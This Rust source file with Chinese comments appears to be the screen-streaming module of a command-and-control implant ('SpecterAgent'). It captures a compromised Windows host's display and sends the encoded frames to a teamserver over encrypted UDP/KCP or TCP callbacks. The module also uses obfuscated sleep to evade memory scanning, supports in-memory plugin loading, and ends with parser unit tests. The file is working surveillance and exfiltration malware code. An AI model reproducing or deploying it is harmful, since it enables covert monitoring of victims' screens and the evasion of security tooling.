                                height = streamer.height(),
                                "屏幕流独立线程已热切换分辨率档位"
                            );
                        }
                        break;
                    }
                    Ok(ScreenWorkerCommand::SetMonitor(new_monitor)) => {
                        if streamer.monitor_index() != new_monitor
                            && streamer.set_monitor_index(new_monitor).is_ok()
                        {
                            let _ = udp.send_kcp_channel(
                                super::kcp_channels::KCP_CHAN_RTT_PROBE,
                                0,
                                &[streamer.monitor_count(), streamer.monitor_index()],
                            );
                            info!(
                                request_id,
                                monitor_index = streamer.monitor_index(),
                                monitor_count = streamer.monitor_count(),
                                width = streamer.width(),
                                height = streamer.height(),
                                "屏幕流独立线程已热切换显示器"
                            );
                        }
                        break;
                    }
                    Err(std_mpsc::RecvTimeoutError::Timeout) => break,
                }
            }
            streamer.record_sleep_elapsed(sleep_start.elapsed());
        }
    }

    let stats = udp.stats();
    info!(
        request_id,
        datagrams_sent = stats.datagrams_sent,
        datagrams_received = stats.datagrams_received,
        datagrams_rejected = stats.datagrams_rejected,
        frames_sent = stats.frames_sent,
        frames_dropped = stats.frames_dropped,
        fec_recoveries = stats.fec_recoveries,
        nacks_sent = stats.nacks_sent,
        retransmits_sent = stats.retransmits_sent,
        idr_requests_received = stats.idr_requests_received,
        send_failures = udp.send_failures(),
        "屏幕流独立推流线程与 UDP 发端已停止"
    );
}

#[cfg(windows)]
impl SpecterAgent {
    /// 按需创建独立实时 UDP/KCP 通道（不依赖 2590 屏幕推流）。
    ///
    /// 返回 `true` 表示当前有可用的 worker 或内联 UDP/KCP 通道。
    pub(super) fn ensure_realtime_transport(&mut self) -> bool {
        if self.screen_worker.as_ref().is_some_and(|worker| worker.is_alive()) {
            return true;
        }
        if self.screen_udp.is_some() {
            return true;
        }
        let Some(udp) = self.try_open_realtime_udp() else {
            return false;
        };
        info!("独立实时 UDP/KCP 通道已按需建立（未开启屏幕推流）");
        self.screen_udp = Some(udp);
        if let Some(udp) = self.screen_udp.as_mut() {
            // 发一条 KCP announce 让 core 立刻登记 peer，后续可下发 ControlWake。
            let _ = udp.send_kcp_channel(super::kcp_channels::KCP_CHAN_RTT_PROBE, 0, &[0u8]);
        }
        true
    }

    /// 获取当前已存在的 KCP 会话句柄（不按需建链）。
    pub(super) fn screen_existing_kcp_session(&self) -> Option<Arc<Mutex<KcpSession>>> {
        if let Some(worker) = self.screen_worker.as_ref()
            && let Some(session) = worker.kcp_session()
        {
            return Some(session);
        }
        self.screen_udp.as_ref().and_then(|udp| udp.kcp_session())
    }

    /// 获取当前可用的 KCP 会话句柄（独立推流线程优先，其次内联 UDP；必要时按需建链）。
    pub(super) fn screen_kcp_session(&mut self) -> Option<Arc<Mutex<KcpSession>>> {
        if let Some(worker) = self.screen_worker.as_ref()
            && let Some(session) = worker.kcp_session()
        {
            return Some(session);
        }
        if self.screen_udp.is_none() {
            let _ = self.ensure_realtime_transport();
        }
        self.screen_udp.as_ref().and_then(|udp| udp.kcp_session())
    }

    /// 通过当前可用的 KCP 通道发送业务包（文件下载、BOF 输出等）。
    pub(super) fn send_screen_kcp_channel(
        &mut self,
        channel: u32,
        request_id: u32,
        payload: &[u8],
    ) -> Option<SendOutcome> {
        if let Some(worker) = self.screen_worker.as_ref().filter(|w| w.is_alive()) {
            return Some(worker.send_kcp_channel(channel, request_id, payload));
        }
        if self.screen_udp.is_none() && !self.ensure_realtime_transport() {
            return None;
        }
        self.screen_udp.as_mut().map(|udp| udp.send_kcp_channel(channel, request_id, payload))
    }

    /// 若独立推流线程已异常退出，及时回收句柄。
    fn reap_dead_screen_worker(&mut self) {
        if self.screen_worker.as_ref().is_some_and(|worker| !worker.is_alive()) {
            if let Some(worker) = self.screen_worker.take() {
                worker.stop();
            }
            self.screen_request_id = 0;
        }
    }

    /// 处理 2590 任务包；返回 `true` 表示该包已被本模块消费。
    ///
    /// 调用方必须在 `dispatch()` 之前调用：dispatch 不认识 2590，会回一个
    /// 「未知命令」错误，把这条控制命令当成失败。
    pub(super) fn handle_screen_command(
        &mut self,
        command_id: u32,
        request_id: u32,
        payload: &[u8],
    ) -> Result<bool, crate::dispatch::DispatchResult> {
        if command_id != u32::from(DemonCommand::CommandScreenStream) {
            return Ok(false);
        }
        match parse_screen_action(payload) {
            ScreenAction::Start => match self.start_screen_stream(request_id, payload) {
                Ok(()) => Ok(true),
                Err(error) => {
                    warn!(request_id, %error, "屏幕流启动失败");
                    Err(crate::dispatch::error_output_response(&format!("屏幕流启动失败：{error}")))
                }
            },
            ScreenAction::Stop => {
                self.stop_screen_stream();
                Ok(true)
            }
            ScreenAction::Ignore => {
                warn!(
                    payload_len = payload.len(),
                    "屏幕流命令缺少有效动作字节（1=启动，0=停止），已忽略"
                );
                Ok(true)
            }
        }
    }

    /// 解析本次推流实际生效的目标帧率：2590 显式指定优先，其次环境变量，最后默认 60 fps。
    fn effective_screen_target_fps(&self) -> u32 {
        self.screen_target_fps.unwrap_or_else(target_fps)
    }

    /// 创建推流管道。
    ///
    /// 优先打开 UDP 并交给独立 OS 线程运行（彻底隔绝 HTTP 心跳与命令执行抖动）；
    /// 若 UDP 不可用（例如 Legacy 会话或端口不可达），自动退回主循环内联 TCP 2590 回调。
    /// 已在推流时收到新的帧率或分辨率档位，直接热切换而不中断 UDP 会话。
    fn start_screen_stream(&mut self, request_id: u32, payload: &[u8]) -> Result<(), String> {
        if let Err(error) = crate::plugin::ensure_realtime_plugins() {
            warn!(request_id, %error, "屏幕流启动前实时插件加载失败");
            return Err(error);
        }
        self.reap_dead_screen_worker();

        let requested_fps = parse_screen_target_fps(payload);
        if let Some(fps) = requested_fps {
            self.screen_target_fps = Some(fps);
        }
        let requested_max_height = parse_screen_max_height(payload);
        if let Some(max_height) = requested_max_height {
            self.screen_max_height = max_height;
        }
        let requested_monitor = parse_screen_monitor_index(payload);
        if let Some(monitor_index) = requested_monitor {
            self.screen_monitor_index = monitor_index;
        }

        if let Some(worker) = self.screen_worker.as_mut() {
            let was_suspended = worker.is_suspended();
            let mut updated = false;
            if let Some(fps) = requested_fps
                && worker.target_fps != fps
            {
                worker.set_target_fps(fps);
                updated = true;
            }
            if let Some(max_height) = requested_max_height
                && worker.max_output_height != max_height
            {
                worker.set_max_output_height(max_height);
                updated = true;
            }
            if let Some(monitor_index) = requested_monitor
                && worker.monitor_index != monitor_index
            {
                worker.set_monitor_index(monitor_index);
                updated = true;
            }
            if was_suspended {
                worker.resume();
                info!(request_id, "屏幕流从保温态恢复，复用现有采集/编码管线");
            } else if !updated {
                info!(request_id, "屏幕流独立线程已在运行，忽略重复启动");
            }
            return Ok(());
        }

        if let Some(streamer) = self.screen_stream.as_mut() {
            let mut updated = false;
            if let Some(fps) = requested_fps
                && streamer.target_fps() != fps
            {
                match streamer.set_target_fps(fps) {
                    Ok(()) => {
                        info!(request_id, target_fps = fps, "屏幕流运行中已切换目标帧率");
                        updated = true;
                    }
                    Err(error) => {
                        warn!(request_id, target_fps = fps, %error, "屏幕流热切换目标帧率失败");
                    }
                }
            }
            if let Some(max_height) = requested_max_height
                && streamer.max_output_height() != max_height
            {
                match streamer.set_max_output_height(max_height) {
                    Ok(()) => {
                        info!(
                            request_id,
                            max_output_height = ?max_height,
                            "屏幕流运行中已切换分辨率档位"
                        );
                        updated = true;
                    }
                    Err(error) => {
                        warn!(
                            request_id,
                            max_output_height = ?max_height,
                            %error,
                            "屏幕流热切换分辨率档位失败"
                        );
                    }
                }
            }
            if let Some(monitor_index) = requested_monitor
                && streamer.monitor_index() != monitor_index
            {
                match streamer.set_monitor_index(monitor_index) {
                    Ok(()) => {
                        info!(request_id, monitor_index, "屏幕流运行中已切换显示器");
                        updated = true;
                    }
                    Err(error) => {
                        warn!(request_id, monitor_index, %error, "屏幕流热切换显示器失败");
                    }
                }
            }
            if !updated {
                info!(request_id, "屏幕流已在运行，忽略重复启动");
            }
            return Ok(());
        }

        let fps = self.effective_screen_target_fps();
        let max_height = self.screen_max_height;
        let monitor_index = self.screen_monitor_index;

        // 优先尝试建立 UDP 并交给独立 OS 线程：不受主循环 HTTP checkin / shell / download 阻塞。
        // 若独立实时 KCP 通道已提前存在且端口一致，直接复用，避免重置 KCP 会话。
        // U4 试点：仅当 memory_execute=1 且无 UDP 加速通道时，允许内联采集走
        // screen-capture 插件；插件加载/初始化失败即报错，不静默回退原生。
        #[cfg(windows)]
        let plugin_capture = self.config.memory_execute == 1;
        #[cfg(windows)]
        if plugin_capture && self.screen_udp.is_none() {
            if let Err(error) = crate::plugin::ensure_screen_capture_plugin() {
                warn!(request_id, %error, "屏幕流插件加载失败");
                return Err(error);
            }
            if let Err(error) = crate::plugin::screen_capture_init(
                0,
                max_height.unwrap_or(0),
                u32::from(monitor_index),
                fps,
            ) {
                warn!(request_id, %error, "屏幕流插件初始化失败");
                return Err(error);
            }
            self.screen_stream = None;
            self.screen_request_id = request_id;
            self.screen_error_streak = 0;
            info!(request_id, "屏幕流已启动（screen-capture 插件内联模式）");
            return Ok(());
        }
        let requested_port =
            super::screen_udp::parse_screen_endpoint(payload).map_or(0, |(_host, port)| port);
        let reusable = self
            .screen_udp
            .as_ref()
            .filter(|udp| requested_port == 0 || udp.peer_port() == requested_port)
            .is_some();
        let opened_udp = if reusable {
            self.screen_udp.take()
        } else {
            let existing_kcp = self.screen_udp.take().and_then(|udp| udp.kcp_handle());
            self.try_open_screen_udp(payload, existing_kcp)
        };
        if let Some(udp) = opened_udp {
            match spawn_screen_worker(request_id, fps, max_height, monitor_index, udp) {
                Ok(worker) => {
                    self.screen_worker = Some(worker);
                    self.screen_request_id = request_id;
                    self.screen_error_streak = 0;
                    return Ok(());
                }
                Err(error) => {
                    warn!(
                        request_id,
                        %error,
                        "创建屏幕流独立线程失败，回退主循环内联推流"
                    );
                }
            }
        }

        match ScreenStreamer::new_with_monitor(fps, max_height, monitor_index) {
            Ok(streamer) => {
                info!(
                    request_id,
                    width = streamer.width(),
                    height = streamer.height(),
                    target_fps = fps,
                    max_output_height = ?max_height,
                    hardware = streamer.is_hardware(),
                    encoder = streamer.encoder_name(),
                    bitrate_bps = streamer.bitrate_bps(),
                    "屏幕流已启动（内联回退模式）"
                );
                self.screen_stream = Some(streamer);
                self.screen_request_id = request_id;
                self.screen_error_streak = 0;
                // 只在真正开始推流后提升定时器精度，空闲轮询保持系统默认。
                enable_high_resolution_timer();
                // 再次尝试打开内联 UDP（若上面只是 spawn 失败仍可走 UDP）。
                self.screen_udp = self.try_open_screen_udp(payload, None);
                Ok(())
            }
            Err(error) => {
                warn!(request_id, %error, "屏幕流启动失败（采集器/编码器不可用）");
                Err(format!("采集器/编码器不可用：{error}"))
            }
        }
    }

    /// 尝试为本次推流建立 UDP 加速通道。
    ///
    /// 只有 ECDH 会话能提供与 teamserver 一致的 32 字节会话密钥：屏幕密钥
    /// 由它经 HKDF 派生，两端必须同源。Legacy 回调用的是 Demon AES key，
    /// 派生结果与 teamserver 侧注册表对不上，因此直接跳过并继续走回调。
    ///
    /// 载荷格式见 `docs/SCREEN-STREAM-PROTOCOL.md` §10：动作字节之后是
    /// 端口（大端 2 字节）与可选主机名。解析失败按「没给端点」处理，
    /// 让配置值与回调 URL 主机名接管。
    fn try_open_screen_udp(
        &self,
        payload: &[u8],
        existing_kcp: Option<Arc<Mutex<KcpSession>>>,
    ) -> Option<super::screen_udp::ScreenUdpTransport> {
        let session_key = match self.ecdh_session.as_ref() {
            Some(session) => session.session_key,
            None => {
                info!("当前会话没有 ECDH 密钥，屏幕流继续走 TCP 回调");
                return None;
            }
        };

        // 端点解析失败不是错误：主机名/端口都还有配置与回调 URL 两层兜底。
        let endpoint = super::screen_udp::parse_screen_endpoint(payload).unwrap_or((None, 0));
        super::screen_udp::ScreenUdpTransport::try_open(
            self.agent_id,
            &session_key,
            &self.config,
            endpoint,
            true,
            existing_kcp,
        )
    }

    /// 建立不提前发屏幕保活的独立实时 UDP/KCP 通道。
    fn try_open_realtime_udp(&self) -> Option<super::screen_udp::ScreenUdpTransport> {
        let session_key = self.ecdh_session.as_ref()?.session_key;
        super::screen_udp::ScreenUdpTransport::try_open(
            self.agent_id,
            &session_key,
            &self.config,
            (None, 0),
            false,
            None,
        )
    }

    /// 丢弃推流管道或停止独立推流线程。DXGI/MF 对象随 `drop` 释放，不需要额外清理步骤。
    fn stop_screen_stream(&mut self) {
        #[cfg(windows)]
        if self.config.memory_execute == 1
            && self.screen_stream.is_none()
            && let Err(error) = crate::plugin::screen_capture_stop()
        {
            warn!(%error, "屏幕采集插件停止失败");
        }
        if let Some(worker) = self.screen_worker.as_mut() {
            worker.suspend();
            info!(
                request_id = self.screen_request_id,
                hold_secs = SCREEN_WORKER_WARM_HOLD.as_secs(),
                "屏幕流已暂停（管线进入保温态）"
            );
        }
        if self.screen_stream.take().is_some() {
            // 推流结束立刻恢复系统定时器精度，不影响 agent 的其他工作。
            disable_high_resolution_timer();
            info!(request_id = self.screen_request_id, "屏幕流已停止");
        }
        // UDP 通道随之关闭；关闭前打一条汇总，便于区分「链路丢包」与
        // 「采集/编码有问题」——前者看 NACK/重传/FEC，后者看失败计数。
        if let Some(udp) = self.screen_udp.take() {
            let stats = udp.stats();
            info!(
                datagrams_sent = stats.datagrams_sent,
                datagrams_received = stats.datagrams_received,
                datagrams_rejected = stats.datagrams_rejected,
                frames_sent = stats.frames_sent,
                frames_dropped = stats.frames_dropped,
                fec_recoveries = stats.fec_recoveries,
                nacks_sent = stats.nacks_sent,
                retransmits_sent = stats.retransmits_sent,
                idr_requests_received = stats.idr_requests_received,
                send_failures = udp.send_failures(),
                "屏幕 UDP 发端已关闭"
            );
        }
        self.screen_request_id = 0;
        self.screen_error_streak = 0;
        self.screen_target_fps = None;
        self.screen_max_height = None;
    }

    /// 推进一拍采集/编码，并把产出的帧全部发出去；返回本拍是否实际发出至少一帧。
    ///
    /// `acquire_wait_ms` 是本次抓帧的阻塞上限，由主循环按目标帧率算好传入：
    /// 同一轮 `sleep_with_stream` 内所有帧复用同一个值，避免每帧读环境变量。
    /// 没有新画面时 `pump()` 返回空列表，这是正常情况，不计失败。
    pub(super) async fn pump_and_send_screen(&mut self, acquire_wait_ms: u32) -> bool {
        #[cfg(windows)]
        if self.config.memory_execute == 1
            && self.screen_stream.is_none()
            && self.screen_udp.is_none()
        {
            let plugin_result = crate::plugin::screen_capture_pump();
            let (count, bytes) = match plugin_result {
                Ok(value) => value,
                Err(error) => {
                    self.record_screen_failure(&format!("屏幕采集插件失败：{error}"));
                    return false;
                }
            };
            let mut offset = 0usize;
            let mut emitted_any = false;
            while offset < bytes.len() {
                match red_cell_common::demon::ScreenFrame::decode(&bytes[offset..]) {
                    Ok(frame) => {
                        let consumed =
                            red_cell_common::demon::SCREEN_FRAME_HEADER_LEN + frame.payload.len();
                        offset += consumed;
                        emitted_any = true;
                        let payload = bytes[offset - consumed..offset].to_vec();
                        if !self.send_screen_payload(&payload).await {
                            self.record_screen_failure("屏幕帧发送失败");
                            return emitted_any;
                        }
                    }
                    Err(error) => {
                        self.record_screen_failure(&format!("屏幕采集插件帧解码失败：{error}"));
                        return emitted_any;
                    }
                }
            }
            if count as usize > 0 && !emitted_any {
                self.record_screen_failure("屏幕采集插件返回帧数与实际字节不一致");
                return false;
            }
            self.screen_error_streak = 0;
            return emitted_any;
        }
        // UDP 通道必须每一拍无条件推进：即使这一拍采集失败，NACK、保活包与
        // 对端的关键帧请求也要按时处理，否则对端会误判链路已断。
        let (keyframe_requested, send_failures) = match self.screen_udp.as_mut() {
            Some(udp) => {
                udp.pump();
                // 关键帧请求与发送失败累计必须在同一处取走：前者决定要不要补
                // IDR，后者决定编码前是否该丢帧，两者都只对本拍有意义。
                (udp.take_keyframe_request(), Some(udp.send_failures()))
            }
            // 没有 UDP 通道时明确传 None：TCP 路径没有发送失败测点，
            // 自适应码率必须关闭，不能把「无信号」当成链路健康。
            None => (false, None),
        };

        // 本拍抓帧最多阻塞一个帧间隔：采集阻塞本身就是节拍源。
        let pump_result = match self.screen_stream.as_mut() {
            Some(streamer) => {
                // 先喂背压信号再 pump：编码器必须在决定「这一拍要不要抓帧」
                // 之前就知道上一拍的链路状况。
                streamer.note_transport_pressure(send_failures);
                if keyframe_requested {
                    // 丢包后尽快恢复画面：立刻向编码器要一个 IDR，而不是等
                    // 下一帧自然关键帧（默认 GOP 可能长达数秒）。
                    if streamer.force_keyframe() {
                        info!("收到对端关键帧请求，已通知编码器生成 IDR");
                    } else {
                        warn!("收到对端关键帧请求，但被编码器节流拦下，下一拍重试");
                    }
                }
                // 统计整拍耗时：采集 + 转换 + 提交 + 取码流都算在内。
                let pump_start = Instant::now();
                let result = streamer.pump(acquire_wait_ms);
                streamer.record_pump_elapsed(pump_start.elapsed());
                result
            }
            None => return false,
        };

        let frames = match pump_result {
            Ok(frames) => frames,
            Err(error) => {
                self.record_screen_failure(&format!("编码管道失败：{error}"));
                return false;
            }
        };

        let emitted_any = !frames.is_empty();
        for frame in frames {
            let is_idr = frame.flags.is_keyframe();
            let encoder_hardware = frame.flags.is_hardware_encoder();
            // 发送耗时单独统计：长连接失效、TLS 重建、网络抖动都会在这里体现。
            let send_start = Instant::now();
            let sent = if self.screen_udp.is_some() {
                // UDP 分支直接把裸载荷交给通道：分片、加密、FEC 与重传都在
                // `ScreenChannel` 内部完成。这里若再套 `encode()` 的 26 字节
                // 帧头，接收端会多解析一层直接判坏包。
                let queued = self.screen_udp.as_mut().is_some_and(|udp| {
                    udp.send_video_frame(&frame.payload, is_idr, encoder_hardware)
                });
                if !queued {
                    // 单帧入队失败（内核发送队列满）只丢这一帧：接收端按序号
                    // 缺口触发 NACK / 关键帧请求，下一帧 IDR 就能恢复画面。
                    // 不能计入推流失败计数，否则队列抖动一次就会把整条 UDP
                    // 通道关掉、退回高延迟的 TCP 回调。
                    warn!(
                        frame_seq = frame.frame_seq,
                        bytes = frame.payload.len(),
                        "屏幕 UDP 帧入队失败，丢弃该帧"
                    );
                }
                true
            } else {
                match frame.encode() {
                    Ok(payload) => self.send_screen_payload(&payload).await,
                    Err(error) => {
                        // 编码失败只丢这一帧：帧序号继续走，接收端按序号差值补关键帧。
                        warn!(frame_seq = frame.frame_seq, %error, "屏幕帧编码失败，丢弃该帧");
                        continue;
                    }
                }
            };
            if let Some(streamer) = self.screen_stream.as_mut() {
                streamer.record_send_elapsed(send_start.elapsed());
            }
            if !sent {
                self.record_screen_failure("屏幕帧发送失败");
                return emitted_any;
            }
        }

        // 一整拍（含发送）都成功才清零，防止「偶尔成功一帧」掩盖持续故障。
        self.screen_error_streak = 0;
        emitted_any
    }

    /// 通过 ECDH Native v3 回调发送一帧；返回是否成功。
    ///
    /// 只服务 TCP 回调通道：UDP 加速通道在 [`Self::pump_and_send_screen`]
    /// 里直接把裸载荷交给 `screen_udp`，不会走到这里。
    async fn send_screen_payload(&mut self, payload: &[u8]) -> bool {
        let command_id = u32::from(DemonCommand::CommandScreenStream);
        let request_id = self.screen_request_id;
        let result = self.ecdh_send_raw_callback(command_id, request_id, payload).await;

        match result {
            Ok(()) => true,
            Err(error) => {
                warn!(bytes = payload.len(), %error, "屏幕帧发送失败");
                false
            }
        }
    }

    /// 记录一次失败；达到阈值就停流，避免无限重试。
    fn record_screen_failure(&mut self, reason: &str) {
        self.screen_error_streak = self.screen_error_streak.saturating_add(1);
        if self.screen_error_streak >= MAX_CONSECUTIVE_SCREEN_FAILURES {
            warn!(reason, failures = self.screen_error_streak, "屏幕流连续失败，自动停止推流");
            self.stop_screen_stream();
        } else {
            warn!(reason, failures = self.screen_error_streak, "屏幕流本次失败，下一拍重试");
        }
    }

    /// 睡眠 `delay_ms`：未推流时保持原混淆睡眠，推流时按目标帧率推帧。
    ///
    /// 节拍模型与 rustdesk 一致：先推进一拍（采集会阻塞到新帧或帧间隔
    /// 超时），再把「本拍耗时」补足到一个帧间隔。处理已经超时就立刻进入
    /// 下一拍，不做任何固定睡眠，避免把编码延迟串行叠加到每一帧。
    pub(super) async fn sleep_with_stream(&mut self, delay_ms: u64) {
        self.reap_dead_screen_worker();
        if self.screen_worker.is_some() {
            // 独立推流线程运行期间严禁 Cronos 混淆睡眠（XOR `.rdata` 会打崩后台 DXGI/MF 线程），
            // 直接普通异步睡眠，把主循环与推流节拍完全解耦。
            tokio::time::sleep(Duration::from_millis(delay_ms)).await;
            return;
        }
        if self.screen_stream.is_none() {
            if self.screen_udp.is_some() {
                // 独立实时 UDP/KCP 通道：没有采集循环，也要按 KCP tick 推进重传/ACK。
                let deadline = Instant::now() + Duration::from_millis(delay_ms);
                loop {
                    let now = Instant::now();
                    if now >= deadline {
                        break;
                    }
                    let mut in_flight = false;
                    if let Some(udp) = self.screen_udp.as_mut() {
                        udp.pump();
                        if udp.take_wake_request() {
                            return;
                        }
                        in_flight = udp.kcp_in_flight();
                    }
                    let remaining = deadline.saturating_duration_since(Instant::now());
                    let poll_ms = if in_flight {
                        u64::from(red_cell_common::transport::kcp::KCP_TICK_INTERVAL_MS)
                    } else {
                        KCP_IDLE_POLL_MS
                    };
                    let slice = remaining.min(Duration::from_millis(poll_ms));
                    if !slice.is_zero() {
                        tokio::time::sleep(slice).await;
                    }
                }
                return;
            }
            crate::sleep_obf::obfuscated_sleep(delay_ms, self.config.sleep_technique).await;
            return;
        }

        // 帧率每轮主循环只解析一次：同一轮内所有帧复用同一个节拍和采集
        // 等待上限，避免每帧读环境变量。
        let interval = frame_interval(self.effective_screen_target_fps());
        let acquire_wait_ms = stream_acquire_wait_ms(interval);
        // 把本轮目标帧间隔交给推流器：静帧复送按同一节拍推进（对齐 rustdesk）。
        if let Some(streamer) = self.screen_stream.as_mut() {
            streamer.set_target_interval(interval);
        }
        let deadline = Instant::now() + Duration::from_millis(delay_ms);
        // 相位锁定节拍基准：下一拍目标时刻固定叠加 `interval`，避免 Windows
        // `thread::sleep` 每次多睡 1~2 ms 造成累积帧率漂移（60 fps 掉到 ~50 fps）。
        let mut next_tick = Instant::now();
        loop {
            let now = Instant::now();
            if now >= deadline {
                break;
            }

            let emitted_any = self.pump_and_send_screen(acquire_wait_ms).await;

            if self.screen_stream.is_none() {
                // 推流已因故障或停止命令关闭；剩余睡眠仍要补满，维持心跳节拍。
                let now = Instant::now();
                if now < deadline {
                    tokio::time::sleep(deadline - now).await;
                }
                break;
            }

            let after_pump = Instant::now();
            let encoder_busy =
                self.screen_stream.as_ref().is_some_and(|streamer| !streamer.needs_input());
            // 硬件编码器还在消化上一帧且本拍未吐出新包：短睡 2 ms 后立即再查事件，
            // 不把剩余整拍（16.7 / 33.3 ms）白白浪费在空睡里。
            let sleep_for = if !emitted_any && encoder_busy {
                next_tick = after_pump;
                ENCODER_BUSY_POLL_INTERVAL.min(deadline.saturating_duration_since(after_pump))
            } else {
                next_tick += interval;
                // 若单拍耗时已经超过整整一个帧间隔，重对齐相位，不爆发追帧。
                if next_tick < after_pump {
                    next_tick = after_pump;
                }
                next_tick
                    .saturating_duration_since(after_pump)
                    .min(deadline.saturating_duration_since(after_pump))
            };
            if !sleep_for.is_zero() {
                // Tokio 定时器在 9 ms 级别会固定多睡 1.3~1.6 ms（本机实测）。
                // 本 agent 跑在 current_thread 运行时上，阻塞一个线程即阻塞全局；
                // 但这段 sleep 本身就是主循环本体，占住线程换准节拍是划算的。
                let sleep_start = Instant::now();
                std::thread::sleep(sleep_for);
                if let Some(streamer) = self.screen_stream.as_mut() {
                    streamer.record_sleep_elapsed(sleep_start.elapsed());
                }
            }
        }
    }
}

#[cfg(not(windows))]
impl SpecterAgent {
    /// 非 Windows 构建没有 DXGI/MF，2590 一律不认领（交给 dispatch 报不支持）。
    pub(super) fn handle_screen_command(
        &mut self,
        _command_id: u32,
        _request_id: u32,
        _payload: &[u8],
    ) -> Result<bool, crate::dispatch::DispatchResult> {
        Ok(false)
    }

    /// 非 Windows 构建没有独立实时通道，按需建链恒失败。
    pub(super) fn ensure_realtime_transport(&mut self) -> bool {
        false
    }

    /// 非 Windows 构建退化为普通混淆睡眠。
    pub(super) async fn sleep_with_stream(&mut self, delay_ms: u64) {
        crate::sleep_obf::obfuscated_sleep(delay_ms, self.config.sleep_technique).await;
    }

    /// 非 Windows 构建没有推流管道，空实现。
    pub(super) async fn pump_and_send_screen(&mut self, _acquire_wait_ms: u32) {}
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_start_and_stop_actions() {
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_START]), ScreenAction::Start);
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_STOP]), ScreenAction::Stop);
    }

    #[test]
    fn parses_optional_target_fps_from_start_payload() {
        // 旧版单字节 / 仅端口 / 端口+主机载荷不含 fps 字段，返回 None。
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_START]), None);
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29]), None);
        assert_eq!(
            parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29, 2, b'h', b'i']),
            None
        );
        // 新版在 host 之后追加 1 字节 target_fps。
        assert_eq!(
            parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29, 2, b'h', b'i', 60]),
            Some(60)
        );
        // 无主机名（host_len = 0）时直接落在第 4 字节。
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 90]), Some(90));
        // 越界值（0 或 >120）或停止载荷一律忽略。
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 0]), None);
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 200]), None);
        assert_eq!(parse_screen_target_fps(&[SCREEN_ACTION_STOP, 0, 0, 0, 60]), None);
    }

    #[test]
    fn parses_optional_max_height_from_start_payload() {
        // 不带分辨率字节时返回 None。
        assert_eq!(parse_screen_max_height(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 60]), None);
        // 0=原画、1=1080p、2=720p。
        assert_eq!(
            parse_screen_max_height(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 60, 0]),
            Some(None)
        );
        assert_eq!(
            parse_screen_max_height(&[SCREEN_ACTION_START, 0x0A, 0x29, 2, b'h', b'i', 60, 1]),
            Some(Some(1080))
        );
        assert_eq!(
            parse_screen_max_height(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 90, 2]),
            Some(Some(720))
        );
        // 未知编码与停止载荷均忽略。
        assert_eq!(parse_screen_max_height(&[SCREEN_ACTION_START, 0x0A, 0x29, 0, 60, 9]), None);
        assert_eq!(parse_screen_max_height(&[SCREEN_ACTION_STOP, 0, 0, 0, 60, 1]), None);
    }

    #[test]
    fn target_fps_config_falls_back_to_default_on_bad_values() {
        // 缺省、非法文本、0 与超过 120 上限都回退默认值，避免现场误配
        // 把推流节拍改到不可用的量级。
        assert_eq!(parse_target_fps(None), STREAM_TARGET_FPS_DEFAULT);
        assert_eq!(parse_target_fps(Some("abc")), STREAM_TARGET_FPS_DEFAULT);
        assert_eq!(parse_target_fps(Some("0")), STREAM_TARGET_FPS_DEFAULT);
        assert_eq!(parse_target_fps(Some("121")), STREAM_TARGET_FPS_DEFAULT);
        // 合法值原样生效，允许前后空白（环境变量常带换行）。
        assert_eq!(parse_target_fps(Some(" 60 ")), 60);
        assert_eq!(parse_target_fps(Some("120")), STREAM_TARGET_FPS_MAX);
    }

    #[test]
    fn frame_interval_keeps_microsecond_precision() {
        // 30 fps 必须按 33.333 ms 算，按 33 ms 会长期跑快 1%。
        assert_eq!(frame_interval(30), Duration::from_micros(33_333));
        assert_eq!(frame_interval(60), Duration::from_micros(16_666));
        // 越界值先夹紧：0 走 1 fps，999 走 120 fps，不能除零也不能失控。
        assert_eq!(frame_interval(0), Duration::from_secs(1));
        assert_eq!(frame_interval(999), Duration::from_micros(8_333));
    }

    #[test]
    fn acquire_wait_config_falls_back_to_frame_budget() {
        // 缺省值由调用方按帧间隔算出（30 fps → 33 ms），非法值不改变它。
        let default_ms = 33;
        assert_eq!(parse_acquire_wait_ms(None, default_ms), default_ms);
        assert_eq!(parse_acquire_wait_ms(Some("abc"), default_ms), default_ms);
        assert_eq!(parse_acquire_wait_ms(Some("0"), default_ms), default_ms);
        assert_eq!(parse_acquire_wait_ms(Some("101"), default_ms), default_ms);
        // 合法覆盖值原样生效，上限 100 ms。
        assert_eq!(parse_acquire_wait_ms(Some(" 8 "), default_ms), 8);
        assert_eq!(parse_acquire_wait_ms(Some("100"), default_ms), STREAM_ACQUIRE_WAIT_MS_MAX);
    }

    #[test]
    fn ignores_empty_or_unknown_action_bytes() {
        assert_eq!(parse_screen_action(&[]), ScreenAction::Ignore);
        assert_eq!(parse_screen_action(&[2]), ScreenAction::Ignore);
        // 首字节决定动作，后续参数不影响解析结果。
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_START, 9, 9]), ScreenAction::Start);
    }
}
